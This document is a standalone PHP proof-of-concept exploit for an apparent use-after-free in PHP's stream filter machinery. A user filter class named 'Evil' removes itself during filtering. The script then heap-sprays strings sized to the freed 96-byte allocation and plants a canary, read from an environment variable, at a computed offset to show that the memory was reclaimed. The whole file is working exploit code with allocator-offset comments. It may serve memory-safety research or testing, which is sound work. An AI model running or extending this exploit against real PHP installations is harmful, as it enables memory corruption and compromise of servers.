<?php
$canary = hex2bin(getenv('RECLAIM_CANARY'));
$GLOBALS['fres'] = null;
$GLOBALS['canary'] = $canary;

class Evil extends php_user_filter {
    public function filter($in, $out, &$consumed, $closing): int {
        while ($bucket = stream_bucket_make_writeable($in)) {
            $consumed += strlen($bucket->data);
            stream_bucket_append($out, $bucket);
        }
        if ($GLOBALS['fres'] !== null) {
            $r = $GLOBALS['fres'];
            $GLOBALS['fres'] = null;
            stream_filter_remove($r);

            // Object was 88 bytes → bin-96. Spray 71-byte strings (alloc=96).
            // Canary at offset 80 from alloc = val[56] in zend_string.
            $c = $GLOBALS['canary'];
            $pre = str_repeat("\x00", 56);
            $post = str_repeat("\x00", 71 - 56 - strlen($c));
            $spray = [];
            for ($i = 0; $i < 200; $i++) {
                $spray[] = $pre . $c . $post;
            }
            $GLOBALS['_spray'] = $spray;
        }
        return PSFS_PASS_ON;
    }
}
stream_filter_register('evil', Evil::class);

$pair = stream_socket_pair(STREAM_PF_UNIX, STREAM_SOCK_STREAM, STREAM_IPPROTO_IP);
fwrite($pair[0], str_repeat('ABCD', 2000));
$GLOBALS['fres'] = stream_filter_append($pair[1], 'evil', STREAM_FILTER_READ);
fread($pair[1], 65536);
